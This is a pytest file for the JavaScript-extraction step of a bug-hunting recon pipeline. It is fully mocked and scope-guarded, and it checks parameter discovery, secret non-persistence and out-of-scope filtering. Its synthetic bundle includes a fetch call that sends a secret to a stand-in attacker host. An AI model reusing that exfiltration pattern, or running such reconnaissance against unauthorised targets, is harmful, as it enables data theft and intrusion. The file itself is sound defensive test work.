"""S17-JS-EXTRACT core gate: step (7c) of the deterministic recon (PLAN §S17.5–.7).

The SPA fixture runner of ``test_recon_param_discovery`` (scripted httpx + katana under a REAL
``ScopeGuard``) and its ``Site`` (a REAL guarded ``HttpClient`` on an ``httpx.MockTransport``,
no network, no real pacing). Katana reports the ``.js`` as a ``script src``; the ``Site`` serves
a SYNTHETIC bundle. Invariants: I583 (literals), I587 (names only), I589 (trigger), I590
(guarded fetch), I591 (resolution & re-gate), I592 (fusion), I593 (view), I594 (step note).
Nothing here calls a model.
"""

from __future__ import annotations

import itertools
import json
import socket
import uuid
from collections.abc import Callable, Iterator
from pathlib import Path
from typing import Any

import httpx
import pytest

import bughunter.orchestrator.recon_pipeline as rp
from bughunter.memory import Endpoint, Memory
from bughunter.orchestrator.recon_pipeline import OOS_KEYS, run_recon_pipeline
from bughunter.security import Halt, Scope, ScopeGuard
from bughunter.tools.recon.jsextract import MAX_JS_BYTES, MAX_JS_FILES
from bughunter.tools.recon.openapi import SPEC_CANDIDATE_PATHS
from bughunter.tools.recon.params import DISCOVERY_SOURCES, PARAM_SOURCES, merge_params
from test_recon_orchestration import Scripted, _ctx, _hx
from test_recon_param_discovery import (
    CLOCK,
    EVIL,
    HOST,
    ORIGIN,
    Run,
    Site,
    _guard,
    _item,
    _ok,
    _scope,
)

CRAWL = f"{ORIGIN}/"
MAIN_JS = f"{ORIGIN}/static/main.js"
SECRET = "SECRETVALUE123"
BUNDLE = f"""
const API_KEY = "{SECRET}";
function load(uid, base) {{
  fetch('/api/data?id={SECRET}');
  fetch('/x', {{method: 'POST', body: JSON.stringify({{name: '{SECRET}'}})}});
  const fd = new FormData();
  fd.append('avatar', '{SECRET}');
  fd.append('title', uid);
  fetch('/upload', {{method: 'POST', body: fd}});
  fetch('https://{EVIL}/api/collect?k={SECRET}');
  fetch('/users/' + uid);
  fetch(`${{base}}/hidden`);
  fetch('relative/path');
}}
""".encode()
BUNDLE_NOTE = ("1 of 1 JS file(s) parsed, 3 endpoint(s), 4 param name(s), 2 dynamic skipped, "
               "1 relative skipped, 0 too large [oos: 1 dropped]")
BASE_SECTION = "- by source: katana-js 0, form 0, url-query 0, path-id 0, openapi 0"


@pytest.fixture(autouse=True)
def _no_network(monkeypatch: pytest.MonkeyPatch) -> Iterator[None]:
    def refuse(*_a: object, **_k: object) -> None:
        raise AssertionError("real network access in a js-extract test")

    monkeypatch.setattr(socket.socket, "connect", refuse)
    monkeypatch.setattr(socket, "create_connection", refuse)
    monkeypatch.setattr(socket, "getaddrinfo", refuse)
    yield


# --- one pipeline run ------------------------------------------------------------------------

def _katana(*urls: str, page: str = CRAWL) -> str:
    """The crawled page, then one ``script src`` record per URL (no status: katana's own)."""
    rows: list[dict[str, Any]] = [{"request": {"method": "GET", "endpoint": page, "tag": "",
                                               "attribute": "", "source": ""},
                                   "response": {"status_code": 200}}]
    rows += [{"request": {"method": "GET", "endpoint": u, "tag": "script", "attribute": "src",
                          "source": page}, "response": {"status_code": 200}} for u in urls]
    return "".join(json.dumps(r) + "\n" for r in rows)


def _runner(katana: str, extra_httpx: str = "") -> Scripted:
    return Scripted(httpx=[_hx(CRAWL, status_code=200) + "\n" + extra_httpx],
                    katana={CRAWL: katana}, present={"httpx", "katana"})


def _bundle_site(body: bytes = BUNDLE) -> Site:
    return Site({MAIN_JS: _ok(body)})


def _js_run(root: Path, monkeypatch: pytest.MonkeyPatch, *, site: Site | None = None,
            runner: Scripted | None = None, scope: Scope | None = None,
            guard: ScopeGuard | None = None, with_http: bool = True,
            crawl: bool = True) -> Run:
    """One pipeline run with a fixed clock and fixed uuids: the ledger bytes are stable."""
    root.mkdir(parents=True, exist_ok=True)
    counter = itertools.count(1)
    monkeypatch.setattr(uuid, "uuid4", lambda: uuid.UUID(int=next(counter) << 96))
    scope = scope or _scope(HOST)
    guard = guard or _guard(scope)
    site = site or _bundle_site()
    runner = runner or _runner(_katana(MAIN_JS))
    memory = Memory(root / "state", clock=lambda: CLOCK)
    report = run_recon_pipeline(
        scope=scope, guard=guard, ctx=_ctx(root), memory=memory, runner=runner,
        crawl=crawl, http=site.client(guard) if with_http else None, views_dir=root / "ws")
    return Run(root, runner, site, report, memory)


def _js_requests(site: Site) -> list[tuple[str, str]]:
    return [(m, u) for m, u in site.seen if u.endswith((".js", ".mjs"))]


def _outputs(run: Run) -> dict[str, bytes]:
    return {"endpoints": run.memory.endpoints_path.read_bytes(),
            "recon.md": (run.views / "recon.md").read_bytes(),
            "assets.json": (run.views / "assets.json").read_bytes()}


def _raw_files(run: Run) -> list[str]:
    """The tool folder + suffix of every raw file (its name carries a wall-clock stamp)."""
    return sorted(f"{p.parent.relative_to(run.root / 'raw')}/*{p.suffix}"
                  for p in (run.root / "raw").rglob("*") if p.is_file())


class _NarrowingGuard(ScopeGuard):
    """A scope narrowed DURING the run (an operator exclusion landing after the crawl): the
    ``.js`` is already a record when (7c) pre-checks it."""

    narrowed: frozenset[str] = frozenset()

    def covers_url(self, url: str) -> bool:
        return url not in self.narrowed and super().covers_url(url)


# --- I583 literals ---------------------------------------------------------------------------

def test_i583_view_and_oos_literals() -> None:
    assert frozenset({"burp", "js-extract"}) == rp._MD_OPTIONAL_SOURCES
    assert OOS_KEYS == ("phase0", "subfinder", "httpx", "nmap", "httpx_ports", "katana", "gau",
                        "ffuf", "openapi", "nuclei")


# --- (a) / I592 / I594: endpoints + names merged under js-extract ----------------------------

def test_js_endpoints_and_names_reach_the_ledger(tmp_path: Path,
                                                monkeypatch: pytest.MonkeyPatch) -> None:
    run = _js_run(tmp_path, monkeypatch)
    params = run.params()
    assert params[("GET", f"{ORIGIN}/api/data")] == [_item("id", "query", "js-extract")]
    assert params[("POST", f"{ORIGIN}/x")] == [_item("name", "body", "js-extract")]
    assert params[("POST", f"{ORIGIN}/upload")] == [
        _item("avatar", "form", "js-extract"), _item("title", "form", "js-extract")]
    assert params[("GET", MAIN_JS)] == []                    # the bundle itself: a plain record
    for rec in run.records():
        assert "?" not in rec["url"] and "#" not in rec["url"], rec["url"]   # hyp. 743
        assert rec["source"] == "recon" and rec["status"] in (None, 200)
    (step,) = run.step("js-extract")
    assert step.ran and step.note == BUNDLE_NOTE and step.raw_ref == ""
    tools = [s.tool for s in run.report.steps]
    assert tools[tools.index("openapi") + 1] == "js-extract"   # (7c) right after (7b)


# --- (b) / I591: an out-of-scope literal is dropped and booked under "katana" ----------------

def test_out_of_scope_literal_is_dropped_and_counted(tmp_path: Path,
                                                     monkeypatch: pytest.MonkeyPatch) -> None:
    run = _js_run(tmp_path, monkeypatch)
    assert all(EVIL not in u for _m, u in run.params())
    assert run.report.oos_drops["katana"] == 1               # katana's own step dropped none
    assert list(run.report.oos_drops) == list(OOS_KEYS)      # no new OOS key (hyp. 735)
    assert run.inventory()["oos_drops"]["katana"] == 1
    assert run.step("js-extract")[0].note.endswith("[oos: 1 dropped]")
    for name, data in run.files_outside_raw().items():
        assert EVIL.encode() not in data, name


# --- (c) / I590: the ONLY new requests are the GETs of the .js candidates ---------------------

def test_only_the_js_candidates_are_requested(tmp_path: Path,
                                              monkeypatch: pytest.MonkeyPatch) -> None:
    run = _js_run(tmp_path / "on", monkeypatch)
    monkeypatch.setattr(rp, "is_js_url", lambda _u: False)   # (7c) structurally disabled
    ref = _js_run(tmp_path / "ref", monkeypatch)
    assert run.site.seen == [*ref.site.seen, ("GET", MAIN_JS)]   # after the spec candidates
    named = {"/api/data", "/x", "/upload", "/users/", "/hidden", "/api/collect"}
    assert not [u for _m, u in run.site.seen if any(u.split("?")[0].endswith(p) for p in named)]
    assert run.runner.tools() == ref.runner.tools()          # no tool launched by (7c)


def test_candidates_are_never_pre_checked_with_check_url(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """hyp. 567: the pre-check is the NON-consuming covers_url; one check_url per real send."""
    checked: list[str] = []
    real = ScopeGuard.check_url

    def spy(self: ScopeGuard, url: str, *a: Any, **k: Any) -> Any:
        checked.append(url)
        return real(self, url, *a, **k)

    monkeypatch.setattr(ScopeGuard, "check_url", spy)
    run = _js_run(tmp_path, monkeypatch)
    assert checked == [u for _m, u in run.site.seen]
    assert MAIN_JS in checked


# --- (d) / I587: names only — no value, no body, no new raw file ------------------------------

def test_no_value_and_no_body_is_persisted(tmp_path: Path,
                                           monkeypatch: pytest.MonkeyPatch) -> None:
    assert SECRET.encode() in BUNDLE                          # anti-vacuity
    run = _js_run(tmp_path, monkeypatch)
    assert run.step("js-extract")[0].note == BUNDLE_NOTE     # the bundle WAS parsed
    for path in tmp_path.rglob("*"):
        if path.is_file():
            data = path.read_bytes()
            assert SECRET.encode() not in data, path
            assert b"FormData" not in data and b"JSON.stringify" not in data, path
    for step in run.report.steps:
        assert SECRET not in step.note and SECRET not in step.raw_ref
    off = _js_run(tmp_path / "off", monkeypatch, site=Site())
    assert _raw_files(run) == _raw_files(off)                # no new file under raw/


# --- (e) / I586 end to end: a dynamic URL is never resolved -----------------------------------

def test_dynamic_urls_are_never_persisted(tmp_path: Path,
                                          monkeypatch: pytest.MonkeyPatch) -> None:
    run = _js_run(tmp_path, monkeypatch)
    paths = {rec["path"] for rec in run.records()}
    assert paths == {"/", "/static/main.js", "/api/data", "/x", "/upload"}
    assert not any(p.startswith(("/users", "/hidden", "/relative", "/path")) for p in paths)


# --- (f) determinism ---------------------------------------------------------------------------

def test_two_runs_are_byte_identical(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    one = _js_run(tmp_path / "one", monkeypatch)
    two = _js_run(tmp_path / "two", monkeypatch)
    assert _outputs(one) == _outputs(two)
    assert [(s.tool, s.note) for s in one.report.steps] == [
        (s.tool, s.note) for s in two.report.steps]


# --- (g) / I589: no trigger => no step, no request, byte-identical output ---------------------

def _no_trigger(case: str) -> dict[str, Any]:
    """Fresh ``_js_run`` kwargs for one no-trigger case (a new runner on every call)."""
    if case == "no-js":
        return {"runner": _runner(_katana(f"{ORIGIN}/static/app.css"))}
    if case == "no-http":
        return {"with_http": False}
    if case == "no-crawl":
        return {"crawl": False}
    if case == "not-live-origin":  # in scope, recorded, but no live origin (hyp. 736)
        return {"scope": _scope(HOST, "cdn.example.com"),
                "runner": _runner(_katana("https://cdn.example.com/app.js"))}
    if case == "status-404":
        return {"runner": _runner(_katana(MAIN_JS), _hx(MAIN_JS, status_code=404) + "\n")}
    return {"runner": _runner(_katana(f"{ORIGIN}/static/data.json"))}   # .json is not JS


@pytest.mark.parametrize("case", ["no-js", "no-http", "no-crawl", "not-live-origin",
                                  "status-404", "json-not-js"])
def test_i589_no_trigger_means_no_step_and_no_request(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, case: str) -> None:
    run = _js_run(tmp_path / "on", monkeypatch, site=_bundle_site(), **_no_trigger(case))
    assert run.step("js-extract") == []
    assert _js_requests(run.site) == []
    monkeypatch.setattr(rp, "is_js_url", lambda _u: False)   # (7c) structurally disabled
    ref = _js_run(tmp_path / "ref", monkeypatch, site=_bundle_site(), **_no_trigger(case))
    assert _outputs(run) == _outputs(ref)
    assert run.site.seen == ref.site.seen
    assert [(s.tool, s.note) for s in run.report.steps] == [
        (s.tool, s.note) for s in ref.report.steps]
    assert run.report.oos_drops == ref.report.oos_drops


# --- (h) / I593: the "- by source:" line ------------------------------------------------------

def test_by_source_line_shows_js_extract_only_when_nonzero(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    run = _js_run(tmp_path / "on", monkeypatch)
    assert run.section() == [
        f"{BASE_SECTION}, js-extract 4",
        f"- GET {HOST}/api/data: id (query, js-extract)",
        f"- POST {HOST}/upload: avatar (form, js-extract); title (form, js-extract)",
        f"- POST {HOST}/x: name (body, js-extract)",
    ]
    off = _js_run(tmp_path / "off", monkeypatch, site=Site())   # step ran, 0 extracted
    assert off.step("js-extract")[0].note.startswith("0 of 1 JS file(s) parsed, 0 endpoint(s)")
    assert off.section() == [BASE_SECTION]


# --- I592 fusion: js-extract loses every (name, in) collision, never overwrites a record -------

def test_js_extract_loses_collisions_and_keeps_existing_records(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    page = {"request": {"method": "GET", "endpoint": CRAWL, "tag": "", "attribute": "",
                        "source": ""},
            "response": {"status_code": 200,
                         "forms": [{"method": "get", "action": "/api/data",
                                    "parameters": ["id"]}]}}
    katana = json.dumps(page) + "\n" + _katana(MAIN_JS).split("\n", 1)[1]
    data_url = f"{ORIGIN}/api/data"
    extra = _hx(data_url, status_code=200, content_type="application/json") + "\n"
    run = _js_run(tmp_path, monkeypatch, runner=_runner(katana, extra),
                  site=_bundle_site(BUNDLE.replace(b"?id=", b"?sort=1&id=")))
    assert run.params()[("GET", data_url)] == [
        _item("id", "query", "form"), _item("sort", "query", "js-extract")]
    (rec,) = [r for r in run.records() if r["url"] == data_url and r["method"] == "GET"]
    assert rec["status"] == 200 and rec["content_type"] == "application/json"


def test_js_extract_loses_to_every_recon_provenance_and_beats_burp() -> None:
    js = _item("q", "query", "js-extract")
    assert PARAM_SOURCES.index("js-extract") == PARAM_SOURCES.index("burp") - 1
    assert PARAM_SOURCES[-1] == "burp" and "js-extract" in DISCOVERY_SOURCES
    for source in PARAM_SOURCES[:PARAM_SOURCES.index("js-extract")]:
        other = _item("q", "query", source)
        assert merge_params([js, other]) == merge_params([other, js]) == [other], source
    burp = _item("q", "query", "burp")
    assert merge_params([js, burp]) == merge_params([burp, js]) == [js]


def _ep(path: str, *params: dict[str, str]) -> Endpoint:
    return Endpoint(id=f"ep-{path}", ts="", method="GET", url=f"{ORIGIN}{path}", host=HOST,
                    path=path, params=[dict(p) for p in params], auth=False, source="recon",
                    status=None, tested_for=[], notes="", content_type="")


def test_by_source_puts_js_extract_between_openapi_and_burp() -> None:
    eps = [_ep("/a", _item("q", "query", "js-extract"), _item("r", "query", "burp")),
           _ep("/b", _item("s", "body", "js-extract"))]
    assert rp._md_parameters(eps)[0] == f"{BASE_SECTION}, js-extract 2, burp 1"
    assert rp._md_parameters(eps[1:])[0] == f"{BASE_SECTION}, js-extract 1"
    assert rp._md_parameters([_ep("/c", _item("r", "query", "burp"))])[0] == (
        f"{BASE_SECTION}, burp 1")


# --- (i) / I590: a .js larger than MAX_JS_BYTES is never parsed --------------------------------

def test_too_large_js_is_not_parsed(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    head = b"fetch('/api/big?id=1');"
    big = head + b" " * (MAX_JS_BYTES + 1 - len(head))
    assert len(big) == MAX_JS_BYTES + 1
    calls: list[int] = []
    real = rp.extract_js

    def spy(text: str) -> Any:
        calls.append(len(text))
        return real(text)

    monkeypatch.setattr(rp, "extract_js", spy)
    run = _js_run(tmp_path, monkeypatch, site=_bundle_site(big))
    assert calls == []
    assert run.step("js-extract")[0].note == (
        "0 of 1 JS file(s) parsed, 0 endpoint(s), 0 param name(s), 0 dynamic skipped, "
        "0 relative skipped, 1 too large [oos: 0 dropped]")
    assert ("GET", f"{ORIGIN}/api/big") not in run.params()


def test_exactly_max_js_bytes_is_parsed(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(rp, "MAX_JS_BYTES", len(BUNDLE))
    run = _js_run(tmp_path, monkeypatch)
    assert run.step("js-extract")[0].note == BUNDLE_NOTE


# --- (j) / I590: a candidate refused at the pre-check is never requested -----------------------

def test_precheck_refusal_is_never_requested(tmp_path: Path,
                                             monkeypatch: pytest.MonkeyPatch) -> None:
    blocked = f"{ORIGIN}/static/blocked.js"
    scope = _scope(HOST)
    base = _guard(scope)
    guard = _NarrowingGuard(base.assets, base.policy)

    def narrowing_404() -> httpx.Response:  # the scope narrows once (7b) runs: after (7)
        guard.narrowed = frozenset({blocked})
        return httpx.Response(404)

    site = Site({MAIN_JS: _ok(BUNDLE), blocked: _ok(BUNDLE),
                 f"{ORIGIN}{SPEC_CANDIDATE_PATHS[0]}": narrowing_404})
    run = _js_run(tmp_path, monkeypatch, site=site, scope=scope, guard=guard,
                  runner=_runner(_katana(MAIN_JS, blocked)))
    assert ("GET", blocked) in {(r["method"], r["url"]) for r in run.records()}  # a record
    assert _js_requests(site) == [("GET", MAIN_JS)]          # ... never requested
    assert run.step("js-extract")[0].note == BUNDLE_NOTE.replace("[oos: 1", "[oos: 2")
    assert run.report.oos_drops["katana"] == 2


# --- I590: cap, order, failures ----------------------------------------------------------------

def test_at_most_max_js_files_in_sorted_order(tmp_path: Path,
                                              monkeypatch: pytest.MonkeyPatch) -> None:
    files = [f"{ORIGIN}/static/f{i:02d}.js" for i in range(MAX_JS_FILES + 2)]
    run = _js_run(tmp_path, monkeypatch, site=Site(),
                  runner=_runner(_katana(*reversed(files), f"{ORIGIN}/static/m.mjs")))
    expected = sorted([*files, f"{ORIGIN}/static/m.mjs"])[:MAX_JS_FILES]
    assert [u for _m, u in _js_requests(run.site)] == expected
    assert run.step("js-extract")[0].note.startswith(f"0 of {MAX_JS_FILES} JS file(s) parsed")


def test_a_failing_fetch_skips_the_file(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    first = f"{ORIGIN}/static/a.js"

    def boom() -> httpx.Response:
        raise httpx.ConnectError("refused")

    site = Site({first: boom, MAIN_JS: _ok(BUNDLE)})
    run = _js_run(tmp_path, monkeypatch, site=site, runner=_runner(_katana(first, MAIN_JS)))
    assert _js_requests(site) == [("GET", first), ("GET", MAIN_JS)]
    assert run.step("js-extract")[0].note == BUNDLE_NOTE.replace("1 of 1", "1 of 2")


def test_halt_propagates(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    def halt() -> httpx.Response:
        raise Halt("RATE_CAP", "test")

    site = Site({MAIN_JS: halt})
    with pytest.raises(Halt):
        _js_run(tmp_path, monkeypatch, site=site)
    assert _js_requests(site) == [("GET", MAIN_JS)]


def test_non_200_or_empty_body_is_skipped(tmp_path: Path,
                                          monkeypatch: pytest.MonkeyPatch) -> None:
    answers: dict[str, Callable[[], httpx.Response]] = {
        f"{ORIGIN}/static/a.js": lambda: httpx.Response(200, content=b""),
        f"{ORIGIN}/static/b.js": lambda: httpx.Response(302, content=BUNDLE),
        MAIN_JS: _ok(BUNDLE)}
    run = _js_run(tmp_path, monkeypatch, site=Site(answers),
                  runner=_runner(_katana(*answers)))
    assert run.step("js-extract")[0].note == BUNDLE_NOTE.replace("1 of 1", "1 of 3")
